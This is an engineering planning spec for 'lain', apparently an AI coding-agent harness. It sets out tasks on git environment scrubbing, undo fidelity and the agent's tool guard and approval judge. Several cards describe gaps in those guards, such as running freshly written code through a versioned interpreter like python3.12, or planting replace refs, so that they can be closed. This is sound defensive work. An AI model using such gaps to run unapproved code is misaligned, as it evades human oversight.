# Stage 0a: bugs, guards, landing git, gh runner, interim boxes, early deletions

Part of `planning/specs/sandbox-first-boundary.md`. Read that file first: it holds the rules, shared files, rulings and the Execution log for every card here. A dashed node in the graph is a card in another card file or a QA gate.

## Dependency graph

```mermaid
flowchart LR
  T135:::ext
  T67 --> T1
  T7 --> T2
  T3
  T3 --> T4
  T26 --> T4
  T5
  T5 --> T6
  T5 --> T7
  T6 --> T8
  T5 --> T9
  T8 --> T9
  T5 --> T10
  T8 --> T10
  T51 --> T10
  T11
  T5 --> T12
  T7 --> T12
  T10 --> T12
  T11 --> T12
  T13
  T1 --> T14
  T13 --> T14
  T5 --> T15
  T13 --> T15
  T10 --> T16
  T13 --> T16
  T13 --> T17
  T14 --> T17
  T15 --> T17
  T16 --> T17
  T18
  T18 --> T19
  T18 --> T20
  T18 --> T21
  T19 --> T22
  T20 --> T22
  T21 --> T22
  T23
  T24
  T66 --> T26
  T26 --> T28
  T26 --> T29
  T40
  T40 --> T41
  T41 --> T42
  T41 --> T43
  T41 --> T44
  T45
  T45 --> T46
  T46 --> T47
  T46 --> T48
  T46 --> T49
  T47 --> T50
  T48 --> T50
  T49 --> T50
  T26 --> T51
  T49 --> T51
  T68 --> T51
  T135 --> T52
  T5 --> T53
  T52 --> T53
  T44 --> T54
  T52 --> T54
  T5 --> T55
  T52 --> T55
  T56
  T58
  T5 --> T59
  T6 --> T59
  T58 --> T59
  T58 --> T60
  T59 --> T60
  T61
  T61 --> T62
  T62 --> T63
  T64
  T65
  T66
  T66 --> T67
  T26 --> T68
  T64 --> T68
  T66 --> T68
  T67 --> T68
  T1 --> T69
  T67 --> T69
  T210
  T1 --> Q1
  T2 --> Q1
  T3 --> Q1
  T4 --> Q1
  T5 --> Q1
  T6 --> Q1
  T7 --> Q1
  T8 --> Q1
  T9 --> Q1
  T10 --> Q1
  T11 --> Q1
  T12 --> Q1
  T13 --> Q1
  T14 --> Q1
  T15 --> Q1
  T16 --> Q1
  T17 --> Q1
  T18 --> Q1
  T19 --> Q1
  T20 --> Q1
  T21 --> Q1
  T22 --> Q1
  T23 --> Q1
  T24 --> Q1
  T26 --> Q1
  T28 --> Q1
  T29 --> Q1
  T40 --> Q1
  T41 --> Q1
  T42 --> Q1
  T43 --> Q1
  T44 --> Q1
  T45 --> Q1
  T46 --> Q1
  T47 --> Q1
  T48 --> Q1
  T49 --> Q1
  T50 --> Q1
  T51 --> Q1
  T52 --> Q1
  T53 --> Q1
  T54 --> Q1
  T55 --> Q1
  T56 --> Q1
  T58 --> Q1
  T59 --> Q1
  T60 --> Q1
  T61 --> Q1
  T62 --> Q1
  T63 --> Q1
  T64 --> Q1
  T65 --> Q1
  T66 --> Q1
  T67 --> Q1
  T68 --> Q1
  T69 --> Q1
  T210 --> Q1
  classDef ext stroke-dasharray: 4 3
```

## Tasks

### T1: Read versioned interpreters as their interpreter in the run-file tables          [risk: medium]

**Depends on:** none; also after T67 (they edit the same files; order set at assembly)
**Files:**
- `lib/lain/shell/executable/run_files.rb`
- `lib/lain/cli/tool_guard.rb`
- `spec/lain/shell/executable/run_files_spec.rb`
- `spec/lain/cli/tool_guard_spec.rb`
**Reuse:** `Shell::Programs.canonical` (`lib/lain/shell/programs.rb:107`), which already strips a trailing version and applies `ALIASES`. `Shell::Named` calls it at `named.rb:953`.
**Shared-file wiring:** none
**Reachable from:** `Shell::Executable::Resolver#initialize` builds `RunFiles.new(cwd:, stat:)` (`lib/lain/shell/executable/resolver.rb:70`); `CLI::ToolGuard::LeasedPolicy` builds `WrittenCode.new(fresh)` (`lib/lain/cli/tool_guard.rb:484`).

**Acceptance criteria**

```gherkin
Scenario: a versioned python run is a run of its script
  Given a RunFiles over cwd "/work"
  When it is asked for ["python3.12", "fresh.py"], ["python3.14", "fresh.py"], ["ruby3.4", "fresh.rb"] and ["perl5.40", "fresh.pl"]
  Then each returns the absolute path of the named script, as ["python3", "fresh.py"] does today
Scenario: a versioned interpreter keeps its valued options and inline forms
  Given the same RunFiles
  When it is asked for ["python3.12", "-W", "ignore", "fresh.py"] and ["python3.12", "-c", "print(1)"]
  Then the first returns ["/work/fresh.py"] and the second returns [] (inline code runs no file)
Scenario: a leased run cannot run code it wrote under a versioned interpreter
  Given a LeasedPolicy where "fresh.py" was written during the run
  When the call is "python3.12 fresh.py", and again "/usr/bin/env python3.14 fresh.py"
  Then WrittenCode#in lists "fresh.py" and the call is refused with the LEASED_FRESH reason
Scenario: a program that is not an interpreter is untouched
  Given RunFiles asked for ["sqlite3", "db.sqlite"] and ["busybox", "sh"]
  Then neither is read as an interpreter, exactly as before
```
Spec file: `spec/lain/shell/executable/run_files_spec.rb`, `spec/lain/cli/tool_guard_spec.rb` (the third scenario goes through `LeasedPolicy` as built in production, no double for the table)

**Interface** (private shape only)

```ruby
# RunFiles#of: program = Programs.canonical(File.basename(argv.first.to_s)); every table below is keyed by the canonical name
# PYTHONS becomes %w[python]; VALUED loses its "python2" and "python3" keys; INTERPRETERS loses "python2" and "python3"
# WrittenCode#interpreted: INTERPRETERS.include?(Programs.canonical(File.basename(argv.first.to_s)))
```

**Stop and report if:**
- `approval/judge/facts.rb:219` (`Script::INTERPRETERS`, `%w[python3 python ...]`) is a third hand list and its `OPENING` regex `\w+` cannot match `python3.12`. It is out of this card; report whether a heredoc `python3.12 - <<EOF` reaches the judge unmasked.
- Another spec pins `RunFiles::INTERPRETERS` or `PYTHONS` by value (`grep -rn "INTERPRETERS\|PYTHONS" spec/`); list it under Files.
- `Programs.canonical` turns a name the tables treated as a non-interpreter into one (for example `bash5` or `lua5.4`) and a spec for `Shell::Named` then goes red.

---

### T2: Store raw bytes in the shadow repository so undo restores what was on disk          [risk: medium]

**Depends on:** T7
**Files:**
- `lib/lain/workspace/snapshot/scope/shadow_git/repository.rb`
- `lib/lain/workspace/snapshot/scope/shadow_git.rb`
- `spec/lain/workspace/snapshot/scope/shadow_git_spec.rb`
- `spec/lain/cli/command/undo_spec.rb`
**Reuse:** `ShadowGit::Repository#git` (the one place every shadow call builds its env), `Revert::Side`, `TreePair#side`.
**Shared-file wiring:** none
**Reachable from:** `Workspace::Snapshot::Scope::REGISTRY` (`shadow_git: ShadowGit`, `scope.rb:87`) builds the scope; `CLI::Command::Undo` (`undo.rb:121`) applies `pair.moves` through `Workspace::Revert`.

**Acceptance criteria**

```gherkin
Scenario: undo of a CRLF file under text=auto brings the CRLF back
  Given a project whose .gitattributes is "* text=auto" and whose f.txt holds "a\r\nb\r\n"
  And a ShadowGit baseline taken, then the turn writes "a\nc\n" and the settle stages it
  When the Revert applies pair.moves
  Then f.txt holds "a\r\nb\r\n" byte for byte and Revert#blockers was []
Scenario: undo of a file the turn left in its CRLF form is not refused as dirty
  Given the same project and the turn rewrites f.txt as "a\r\nz\r\n"
  When Revert#blockers runs over pair.moves
  Then it returns [] (today it returns :dirty, because disk is compared with the LF blob)
Scenario: an ident keyword survives
  Given .gitattributes "* ident" and a file holding "$Id: keep-me $"
  When the turn changes it and undo runs
  Then the restored file still holds "$Id: keep-me $"
Scenario: a hostile global config changes nothing
  Given a global git config with core.autocrlf=true and a core.attributesFile that says "* text=auto eol=lf"
  When the same CRLF scenario runs
  Then the restored bytes are the CRLF bytes
Scenario: ignore rules still apply
  Given a project .gitignore naming "build/" and a core.excludesFile in the global config
  When the shadow repository stages the tree
  Then ignored paths are not staged, as before
Scenario: a git older than 2.40 keeps today's undo and says so
  Given a git whose `git --version` reads 2.39 (a stubbed version reader; Apple's bundled git on native macOS may be older)
  When the shadow repository opens and a turn's undo runs
  Then undo behaves exactly as today (no GIT_ATTR_SOURCE, no new -c flags) and never fails
  And the journal holds one Telemetry::CapabilityDegraded naming capability raw_bytes_undo and provider "git 2.39"
```
Spec file: `spec/lain/workspace/snapshot/scope/shadow_git_spec.rb` (real git against a tmpdir project, so it is a `:seam`; tag it), `spec/lain/cli/command/undo_spec.rb` for the end-to-end `Undo` scenario.

**Interface** (private shape only)

```ruby
# Repository#git adds to its env:        "GIT_ATTR_SOURCE" => EMPTY_TREE   # 4b825dc642cb6eb9a060e54bf8d69288fbee4904
# and to its argv, before the subcommand: -c core.autocrlf=false -c core.safecrlf=false -c core.attributesFile=/dev/null
# EMPTY_TREE is a constant on Repository; git knows that id without the object existing.
```

**Stop and report if:**
- Design note: the research said "restore from `Ext::Store`". That is wrong in the code. `Snapshot#manifest` (`workspace/snapshot.rb:167`) stores only the paths changed THIS turn, after the turn; the before-turn bytes of a path no earlier snapshot captured are in no Store. The fix is therefore in the shadow repository, which was verified on this box (git 2.55.0): with `GIT_ATTR_SOURCE` set to the empty tree, `core.autocrlf=false` and `core.attributesFile=/dev/null`, `git add` stored CRLF and `$Id: keep $` verbatim even with a global `autocrlf=true` and a global attributes file. Plain `core.autocrlf=false` alone is not enough (an attributes file still converts). If a spec shows `.gitignore` or `core.excludesFile` stopped applying, stop.
- `GIT_ATTR_SOURCE` needs git 2.40 or newer, and an older git ignores an unknown variable silently. The floor is settled: on an older git undo keeps today's behavior and journals a `CapabilityDegraded` naming the git version; it never fails undo. Stop if no journal reaches `Repository.open` from the `Scope::REGISTRY` build (`scope.rb:87`): name the site that can pass one.
- `spec/lain/cli/command/undo_spec.rb:104` and `shadow_git_spec.rb:43,55` build commands with `ShadowGit::GIT_SPAWN_ENV`; they must keep passing, or list the change.
- LFS (a global `filter.lfs`) is unverified here (git-lfs is not installed); do not claim it.

---

### T3: Match a typed digest prefix through one helper that refuses a bare scheme          [risk: low]

**Depends on:** none
**Files:**
- `lib/lain/digest_prefix.rb` (create)
- `lib/lain/cli/command/pin.rb`
- `lib/lain/cli/fork_point.rb`
- `lib/lain/cli/command/rewind.rb`
- `lib/lain/cli/watch/lineage_filter.rb`
- `lib/lain/cli/command/label.rb`
- `spec/lain/digest_prefix_spec.rb` (create)
- `spec/lain/cli/command/pin_spec.rb`
- `spec/lain/cli/fork_point_spec.rb`
- `spec/lain/cli/command/rewind_spec.rb`
- `spec/lain/cli/watch/lineage_filter_spec.rb`
- `spec/lain/cli/command/label_spec.rb`
**Reuse:** `Canonical::DIGEST_ALGORITHM` for the scheme name; the byte-equal `match?` bodies in the 4 files are the code this replaces.
**Shared-file wiring:** none
**Reachable from:** `CLI::Resume#fork_point` (`cli/resume.rb:125`) builds `ForkPoint`; `CLI::Watch#initialize` builds `LineageFilter` (`cli/watch.rb:60`); `Pin::Target`, `Rewind` and `Label` are slash commands the chat dispatcher calls.

**Acceptance criteria**

```gherkin
Scenario: a bare scheme matches nothing
  Given recorded digests "blake3:aa..." and "blake3:bb..."
  When LineageFilter#match? and ForkPoint's matcher are asked about "blake3:"
  Then both answer false for every digest, and `lain watch blake3:` is refused as an empty selector
Scenario: a one-turn file does not resolve a bare scheme
  Given a session file with 1 spawn digest
  When ForkPoint resolves "x@blake3:"
  Then it raises Resume::Refusal naming the selector, and does not return the digest
Scenario: hex with or without the scheme still matches
  Given the digest "blake3:989b401d..."
  Then "989b", "blake3:989b" and "blake3:989b401d" match it, and "98a" and "BLAKE3:989b" do not
Scenario: pin and rewind refuse the bare scheme with their own words
  When /pin blake3: and /rewind blake3: run on a chain with turns
  Then each raises its Refusal naming the grammar, and nothing is pinned or rewound
Scenario: /label does not take a bare scheme for a digest
  When /label blake3: dead end runs
  Then "blake3:" is part of the label text and the head is labeled
```
Spec file: `spec/lain/digest_prefix_spec.rb`, plus the 5 command specs above for the call-site scenarios.

**Interface**

```ruby
module Lain
  # A digest a person typed, taken the way the 5 prefix matchers must: hex after an optional FULL scheme.
  module DigestPrefix
    SCHEME = "#{Canonical::DIGEST_ALGORITHM}:"
    # @return [String, nil] the hex part of a typed prefix, nil unless it is 1 or more lowercase hex characters
    def self.hex(text); end
    # @return [Boolean] false when hex(text) is nil, else whether digest, scheme removed, starts with it
    def self.match?(digest, text); end
    # @return [String] the digest without its scheme
    def self.bare(digest); end
  end
end
```

**Stop and report if:**
- Name: the report says `Digest.matching`, but `Lain::Digest` would shadow stdlib `::Digest` for every file lexically inside `module Lain` (`paths.rb:267`, `provider/residency.rb:55`, `project/trust.rb:192` and 7 more call `Digest::SHA256`). The helper is `DigestPrefix` for that reason.
- `Pin::MIN_PREFIX = 4` counts the 8 characters of the scheme today, so `blake3:a` is accepted by `/pin`. Make it count hex only. If a spec in `pin_spec.rb` pins `blake3:a` as accepted, stop and report; do not keep the old count.
- `label.rb` `DIGEST_SHAPE` is `/\A(?:blake3:\h*|\h{4,})\z/`; the `\h*` is the bare-scheme hole. Do not widen it.
- A spec outside Files names a copied `match?` (`grep -rn "match?" spec/lain/cli | grep -i digest`).

---

### T4: Ban the hand-rolled blake3 prefix idiom with a cop          [risk: low]

**Depends on:** T3; also after T26 (they edit the same files; order set at assembly)
**Files:**
- `.rubocop/cops/lain/digest_prefix.rb` (create)
- `spec/rubocop/cops/lain/digest_prefix_spec.rb` (create)
- `lib/lain/cli/watch.rb`
- `lib/lain/cli/command/fork.rb`
- `lib/lain/agent_states/notices.rb`
- `spec/lain/cli/watch_spec.rb`
- `spec/lain/cli/command/fork_spec.rb`
- `spec/lain/agent_states/notices_spec.rb`
**Reuse:** `Lain::DigestPrefix.bare` from T3; `Lain/GitFixtureScrub` (`.rubocop/cops/lain/git_fixture_scrub.rb`) as the shape of a house cop and its spec.
**Shared-file wiring:**
- `.rubocop.yml`: `Lain/DigestPrefix:` with `Include: ["lib/**/*.rb"]` and no Exclude.
- `spec/rubocop/lain_cops_spec.rb`: `"Lain/DigestPrefix" => []` in `EXEMPTIONS` (proposed shared, see notes).
- `docs/devs/architecture.md`: one sentence in the "helpers that own a rule" paragraph: a typed digest prefix goes through `Lain::DigestPrefix`; `delete_prefix("blake3:")` outside it is a `Lain/DigestPrefix` offense.
**Reachable from:** `rubocop` (commit hook) for the cop; `CLI::Watch#initialize` and `CLI::Command::Fork` for the three display sites.

**Acceptance criteria**

```gherkin
Scenario: the cop flags the idiom
  Given source holding digest.delete_prefix("blake3:").start_with?(prefix)
  When the cop inspects it
  Then it adds one offense on delete_prefix, and none for DigestPrefix.bare(digest)
Scenario: the tree is clean
  When `bundle exec rubocop` runs over lib/
  Then Lain/DigestPrefix reports 0 offenses (watch.rb:276, fork.rb:153 and notices.rb:123 now call DigestPrefix.bare)
Scenario: display output is unchanged
  When `lain watch` prints a digest prefix and /fork names a branch from a digest
  Then the output is byte-equal to before
```
Spec file: `spec/rubocop/cops/lain/digest_prefix_spec.rb`, `spec/lain/cli/watch_spec.rb`, `spec/lain/cli/command/fork_spec.rb`, `spec/lain/agent_states/notices_spec.rb`

**Stop and report if:**
- `grep -rn 'delete_prefix("blake3:")' lib/` still shows a site outside these 3 after T3 (for example one added since). Fix it here or report.
- A `"blake3:"` string literal in `lib/lain/canonical.rb` or `journal/line.rb` is flagged; the cop matches only `delete_prefix` and `start_with?` with that literal, not every string.

---

### T5: Move the git scrub constants into GitEnv and rename every user          [risk: medium]

**Depends on:** none
**Files:**
- `lib/lain/git_env.rb` (create)
- `lib/lain/isolation/worktree.rb`
- `lib/lain/isolation/checkout.rb`
- `lib/lain/isolation/worker_id.rb`
- `lib/lain/isolation/worker_checks.rb`
- `lib/lain/isolation/verifier/command.rb`
- `lib/lain/sensitivity/secrets/identity.rb`
- `lib/lain/workspace/snapshot/scope/shadow_git.rb`
- `lib/lain/workspace/snapshot/scope/shadow_git/repository.rb`
- `lib/lain/confine/profile.rb`
- `lib/lain/confine/profiles.rb`
- `lib/lain/grader/mutation_reinsertion.rb`
- `lib/lain/bench/hot_paths.rb`
- `lib/lain/cli/epic_driver/tip_tests.rb`
- `lib/lain/session_record/provenance.rb`
- `lib/lain/shell/out.rb` (comment only)
- `bin/hot-path-bench`
- `docs/devs/toolchain-traps.md`
- `spec/lain/git_env_spec.rb` (create)
- every spec that names `Worktree::GIT_CONTEXT_SCRUB` or `Worktree::GIT_SPAWN_ENV`: `spec/lain/ci_changed_paths_spec.rb`, `spec/lain/isolation/{clone,merge_coordinator,worker_handoff,working_branch,self_sync,landing_queue,candidate_desk,worktree,gc,worktree_handback,checkout}_spec.rb`, `spec/lain/isolation/merge_coordinator/{batch,drain}_spec.rb`, `spec/lain/shell/out_spec.rb`, `spec/lain/workspace/snapshot/scope/shadow_git_spec.rb`, `spec/lain/survey/walk_spec.rb`, `spec/lain/review/source/github_pr_spec.rb`, `spec/lain/cli/{epic_land,epic_finish,epic}_spec.rb`, `spec/lain/cli/command/undo_spec.rb`, `spec/lain/cli/epic_driver/{factory,issue_actor}_spec.rb`, `spec/lain/forge/{promotion,local_landing}_spec.rb`, `spec/lain/seams/hud_state_outside_the_project_spec.rb`, `spec/lain/epic/spike_split_spec.rb`, `spec/support/seed_repo.rb`
**Reuse:** the two constants as they stand (`isolation/worktree.rb:78` and `:101`), and the `describe "GIT_CONTEXT_SCRUB"` block in `worktree_spec.rb:534`, which moves into `git_env_spec.rb`.
**Shared-file wiring:**
- `docs/devs/architecture.md`: replace each `Isolation::Worktree::GIT_CONTEXT_SCRUB` / `GIT_SPAWN_ENV` mention with `GitEnv::SCRUB` / `GitEnv::SPAWN`.
**Reachable from:** every git spawn that today merges the constant: `Isolation::Checkout#spawned` (`checkout.rb:243`) is the main one.

**Acceptance criteria**

```gherkin
Scenario: the scrub deletes the same 17 names it deleted before
  Given a child started with GitEnv::SCRUB as its environment while the parent exports GIT_DIR, GIT_INDEX_FILE, GIT_REPLACE_REF_BASE and 14 others
  When the child prints its environment
  Then none of the 17 names is present
Scenario: GitEnv::SPAWN is the scrub plus the lazy-fetch stop
  Then GitEnv::SPAWN equals GitEnv::SCRUB.merge("GIT_NO_LAZY_FETCH" => "1") and both are frozen
Scenario: the old constants are gone
  Then Isolation::Worktree has no GIT_CONTEXT_SCRUB, GIT_SPAWN_ENV or NO_LAZY_FETCH constant, and `grep -rn "Worktree::GIT_" lib spec bin docs` finds 0
Scenario: the suite is unchanged
  When `bundle exec rake pspec` runs
  Then the example count equals the count before the card
```
Spec file: `spec/lain/git_env_spec.rb`; the other specs only change a constant name.

**Interface**

```ruby
module Lain
  # The one owner of which git variables lain scrubs from a git it spawns.
  module GitEnv
    SCRUB = { "GIT_DIR" => nil, ... }.freeze      # the 17 names of Worktree::GIT_CONTEXT_SCRUB, nil deletes
    NO_LAZY_FETCH = { "GIT_NO_LAZY_FETCH" => "1" }.freeze
    SPAWN = SCRUB.merge(NO_LAZY_FETCH).freeze
  end
end
```

**Stop and report if:**
- Another card (any cluster) has an open change in a file listed above. This card is purely mechanical and should land first; say so and wait rather than merge a conflict by hand.
- `Worktree::NO_LAZY_FETCH` is read by a file this list lacks (`grep -rn "NO_LAZY_FETCH" lib spec`: `approval/judgement.rb`, `approval/lease_commit.rb`, `approval/composed_term/repository.rb`, `shadow_git.rb`). Rename those reads here and tell T10, whose edit of the same files then starts from the renamed text.
- A `docs/devs/*.md` file other than `toolchain-traps.md` and `architecture.md` names a constant.
- The suite example count differs: a `describe` was dropped in the move.

---

### T6: Scrub GIT_AUTHOR_* and GIT_COMMITTER_* from every git lain spawns          [risk: medium]

**Depends on:** T5
**Files:**
- `lib/lain/git_env.rb`
- `spec/lain/git_env_spec.rb`
- `spec/lain/isolation/checkout_spec.rb`
**Reuse:** `Isolation::Spike::IDENTITY` (`isolation/spike.rb:33`) and `Isolation::GC::IDENTITY` (`isolation/gc.rb:207`), which set the 4 name and email variables on purpose and are merged AFTER the scrub, so they keep working.
**Shared-file wiring:** none
**Reachable from:** `Isolation::Checkout#spawned` (`checkout.rb:243`) merges `GitEnv::SPAWN`; this card widens the constant it merges.

**Acceptance criteria**

```gherkin
Scenario: an inherited identity does not reach a lain git
  Given the parent exports GIT_AUTHOR_NAME, GIT_AUTHOR_EMAIL, GIT_AUTHOR_DATE and the 3 GIT_COMMITTER_* names
  When a Checkout runs `git commit-tree` through Checkout#spawned
  Then the commit carries the identity from git config, not the exported one
Scenario: an identity a caller sets on purpose still wins
  Given Spike or GC commits with its IDENTITY merged over the spawn env
  Then the commit author is "lain <lain@localhost>"
Scenario: the scrub names
  Then GitEnv::SCRUB maps all 6 names to nil, and has 23 entries
```
Spec file: `spec/lain/git_env_spec.rb`, `spec/lain/isolation/checkout_spec.rb`

**Stop and report if:**
- A spec sets `GIT_AUTHOR_NAME` in `ENV` and relies on a lain-spawned commit carrying it (`grep -rn "GIT_AUTHOR\|GIT_COMMITTER" spec/`). List it and change the spec to config.
- A user whose only identity is in the environment now commits as git's guess. That is the case the landing runner (cluster B) pins explicitly; confirm that card reads `git var GIT_COMMITTER_IDENT` or pins the identity, and say so in the report. Cluster B's landing card depends on this one.
- `EMAIL` (the non-GIT_ variable git also reads) is left alone here on purpose; report if a commit path still picks it up.

---

### T7: Make the shadow repository ignore replacement refs          [risk: low]

**Depends on:** T5
**Files:**
- `lib/lain/workspace/snapshot/scope/shadow_git.rb`
- `spec/lain/workspace/snapshot/scope/shadow_git_spec.rb`
**Reuse:** `GitEnv::SPAWN` (T5). The shadow env is `GitEnv::SPAWN` minus the 2 deliberate exceptions it already has (`GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM` are not in the scrub, so nothing to remove).
**Shared-file wiring:** none
**Reachable from:** `Scope::REGISTRY` builds `ShadowGit` (`scope.rb:87`); `Repository#git` and `#init` use `ShadowGit::GIT_SPAWN_ENV`.

**Acceptance criteria**

```gherkin
Scenario: a planted replace ref does not change what undo reads
  Given a shadow repository holding a blob "real", and refs/replace/<blob id> in the same store pointing at a blob "planted"
  When Repository#blob reads the id
  Then it returns "real"
Scenario: the shadow env is the full scrub plus the replace stop
  Then ShadowGit's env equals GitEnv::SPAWN.merge("GIT_NO_REPLACE_OBJECTS" => "1")
  And it still does not delete GIT_CONFIG_GLOBAL or GIT_CONFIG_SYSTEM
Scenario: an inherited GIT_REPLACE_REF_BASE does nothing
  Given the parent exports GIT_REPLACE_REF_BASE=refs/alt/
  Then the shadow call still returns the real blob
```
Spec file: `spec/lain/workspace/snapshot/scope/shadow_git_spec.rb` (real git, tag `:seam`)

**Interface**

```ruby
# ShadowGit::GIT_SPAWN_ENV = GitEnv::SPAWN.merge("GIT_NO_REPLACE_OBJECTS" => "1").freeze
# The 10-name hand list and its comment are deleted; the comment keeps WHY global and system config stay readable.
```

**Stop and report if:**
- `GIT_CONTEXT_SCRUB` maps `GIT_NO_REPLACE_OBJECTS` to nil and `merge` replaces it with "1": confirm in the spec that the final value is "1", not absent. This is the whole bug (drift.md section 4).
- Whether a bash call can write under `$XDG_STATE_HOME/lain` (so plant a `refs/replace`) was not settled by reading. The fix is cheap and stays; do not try to settle it here.
- `undo_spec.rb:104` compares an env to `ShadowGit::GIT_SPAWN_ENV`; it must stay green by naming the constant.

---

### T8: Give GitEnv the predicates its callers re-implement          [risk: low]

**Depends on:** T6
**Files:**
- `lib/lain/git_env.rb`
- `spec/lain/git_env_spec.rb`
**Reuse:** `Config::Table`-style small modules; the 3 `/\AGIT_/` copies (judgement, lease_commit, composed_term/repository) and git's own `git_env_bool` rule are the behavior to match.
**Shared-file wiring:** none
**Reachable from:** T9 (`Confine::Profiles#standard_configs`) and T10 (`Approval::Judgement`, `Approval::LeaseCommit`, `Approval::ComposedTerm::Repository`) call it. It has no caller in this card, so it is deferred to those cards, listed in the notes.

**Acceptance criteria**

```gherkin
Scenario: git's boolean reading of an env value
  Then GitEnv.set?("1"), set?("true"), set?("yes"), set?("on") and set?("2") are true
  And set?("0"), set?("false"), set?("no"), set?("off"), set?("") and set?(nil) are false
Scenario: which names are git variables
  Then GitEnv.git_variable?("GIT_DIR") and ("GIT_CONFIG_GLOBAL") are true and ("GITHUB_TOKEN"), ("EMAIL") are false
Scenario: dropping this process's own git variables
  Given ENV holds GIT_DIR, GIT_CONFIG_GLOBAL and PATH
  When GitEnv.inherited(except: %w[GIT_CONFIG_GLOBAL]) is called
  Then it returns {"GIT_DIR" => nil} only
```
Spec file: `spec/lain/git_env_spec.rb`

**Interface**

```ruby
module GitEnv
  # @return [Boolean] whether git would read this env value as true (git_env_bool)
  def self.set?(value); end
  # @return [Boolean] whether name is a git variable (starts with GIT_)
  def self.git_variable?(name); end
  # @return [Hash{String=>nil}] a nil entry for each GIT_ variable in the process env except the named ones
  def self.inherited(except: [], env: ENV); end
end
```

**Stop and report if:**
- `git_env_bool` accepts more spellings than the list above (it also reads a `git config --bool`-style number). Check `git help config` for the version in use, and a real `GIT_CONFIG_NOSYSTEM=0 git config --system --list` run, before fixing the list.

---

### T9: Read GIT_CONFIG_NOSYSTEM and an empty GIT_CONFIG_GLOBAL the way git does          [risk: low]

**Depends on:** T5, T8
**Files:**
- `lib/lain/confine/profiles.rb`
- `spec/lain/confine/profiles_spec.rb`
**Reuse:** `GitEnv.set?` (T8); `Profiles#standard_configs` and `#user_configs` (`profiles.rb:851`).
**Shared-file wiring:** none
**Reachable from:** `Confine::Profiles#config_files` (`profiles.rb:832`), called when the confined profile builds its globals list and its cache stamp.

**Acceptance criteria**

```gherkin
Scenario: GIT_CONFIG_NOSYSTEM=0 does not hide the system config
  Given env GIT_CONFIG_NOSYSTEM=0 and a system config path /etc/gitconfig
  When standard_configs(env) runs
  Then the list contains /etc/gitconfig (git reads it for 0, false and empty)
Scenario: GIT_CONFIG_NOSYSTEM=1 hides it
  Then the list does not contain it
Scenario: an empty GIT_CONFIG_GLOBAL is no file
  Given env GIT_CONFIG_GLOBAL=""
  When standard_configs(env) runs
  Then the list holds no entry for the process cwd (expand_path("") is the cwd today)
```
Spec file: `spec/lain/confine/profiles_spec.rb`

**Stop and report if:**
- `lease_commit.rb:255-262` appends GLOBAL instead of replacing it (reads more, safe). Leave it; report if you find it relied on this card's change.
- The cache stamp (`profiles.rb:380`, `:796`) changes value for an env that sets neither variable; a stamp spec must stay green without edits for that case.
- `standard_configs` is private; test through `config_files` or the public method that calls it, not by `send`.

---

### T10: Route the three blanket GIT_ env filters through GitEnv          [risk: medium]

**Depends on:** T5, T8; also after T51 (they edit the same files; order set at assembly)
**Files:**
- `lib/lain/approval/judgement.rb`
- `lib/lain/approval/lease_commit.rb`
- `lib/lain/approval/composed_term/repository.rb`
- `spec/lain/approval/judgement_spec.rb`
- `spec/lain/approval/lease_commit_spec.rb`
- `spec/lain/approval/composed_term/repository_spec.rb`
**Reuse:** `GitEnv.inherited(except:)`, `GitEnv.git_variable?` (T8); each file's own `KEPT_ENV` / `USER_CONFIG_ENV` keep-list stays, passed as `except:`.
**Shared-file wiring:** none
**Reachable from:** `Approval::Judgement#config_env` (judgement.rb:267) at the git-read judge; `Approval::LeaseCommit#git_env_free?` (lease_commit.rb:222); `Approval::ComposedTerm::Repository.environment` (repository.rb:66).

**Acceptance criteria**

```gherkin
Scenario: a read the judge makes drops lain's own GIT_ variables and keeps the call's
  Given lain exports GIT_DIR and GIT_INDEX_FILE and the call's env sets GIT_CONFIG_GLOBAL
  When Judgement#config_env builds the env
  Then GIT_DIR and GIT_INDEX_FILE are nil and GIT_CONFIG_GLOBAL is the call's value, as before
Scenario: a lent env holding a git variable is still refused
  Given a LeaseCommit env holding GIT_DIR
  Then git_env_free? is false; with only GIT_CONFIG_GLOBAL it is true
Scenario: the composed-term repository keeps lain's global and system config
  Given lain exports GIT_CONFIG_GLOBAL and GIT_CONFIG_NOSYSTEM and GIT_DIR
  Then Repository.environment keeps the first two and deletes GIT_DIR
Scenario: no private regexp is left
  Then `grep -n "/\\\\AGIT_/" lib/lain/approval` finds 0
```
Spec file: `spec/lain/approval/judgement_spec.rb`, `spec/lain/approval/lease_commit_spec.rb`, `spec/lain/approval/composed_term/repository_spec.rb`

**Stop and report if:**
- T5 renamed `Worktree::NO_LAZY_FETCH` in these 3 files; start from that text.
- `judgement.rb` `HARMLESS_ENV` lists `GIT_AUTHOR_*` and `GIT_COMMITTER_*` as variables that cannot redirect a read. That list is a different question from the scrub (it judges a model's command), and stays as it is.
- Semantics differ between the 3 on purpose (drop all then pass the call's; refuse any; keep two). If a 4th shape is needed in `GitEnv`, stop; do not widen the helper to fit one site.

---

### T11: Delete the dead Project::Resolver::GIT_ENV_SCRUB          [risk: low]

**Depends on:** none
**Files:**
- `lib/lain/project/resolver.rb`
- `spec/lain/project/resolver_spec.rb`
**Reuse:** none; this is a deletion
**Shared-file wiring:** none
**Reachable from:** deletion; no production reader exists (`grep -rn GIT_ENV_SCRUB lib` finds only the definition and a comment).

**Acceptance criteria**

```gherkin
Scenario: the constant is gone and the resolver's behavior is unchanged
  Then Project::Resolver has no GIT_ENV_SCRUB, and its comment no longer tells callers to merge it
  And a Resolver over a directory with an ambient GIT_DIR still names its root by the walk, never by `git rev-parse`
```
Spec file: `spec/lain/project/resolver_spec.rb` (the examples at lines 375, 385 and 390 test only the dead constant against real git; delete them, and keep any example that tests the walk)

**Stop and report if:**
- The examples at `resolver_spec.rb:375-392` assert something about `WorkerEnv` or the walk that no other example covers. Move that assertion to a spec for the real subject instead of deleting it.
- The suite example count drops by more than the examples you deleted.

---

### T12: Ban hand-built git scrubs with a cop          [risk: low]

**Depends on:** T5, T7, T10, T11
**Files:**
- `.rubocop/cops/lain/git_env_scrub.rb` (create)
- `spec/rubocop/cops/lain/git_env_scrub_spec.rb` (create)
**Reuse:** `.rubocop/cops/lain/git_fixture_scrub.rb` for the shape; `Lain/GitFixtureScrub` is the spec-only sibling.
**Shared-file wiring:**
- `.rubocop.yml`: `Lain/GitEnvScrub:` with `Include: ["lib/**/*.rb"]` and `Exclude: ["lib/lain/git_env.rb"]`, with the reason as a comment.
- `spec/rubocop/lain_cops_spec.rb`: `"Lain/GitEnvScrub" => ["lib/lain/git_env.rb"]` in `EXEMPTIONS`.
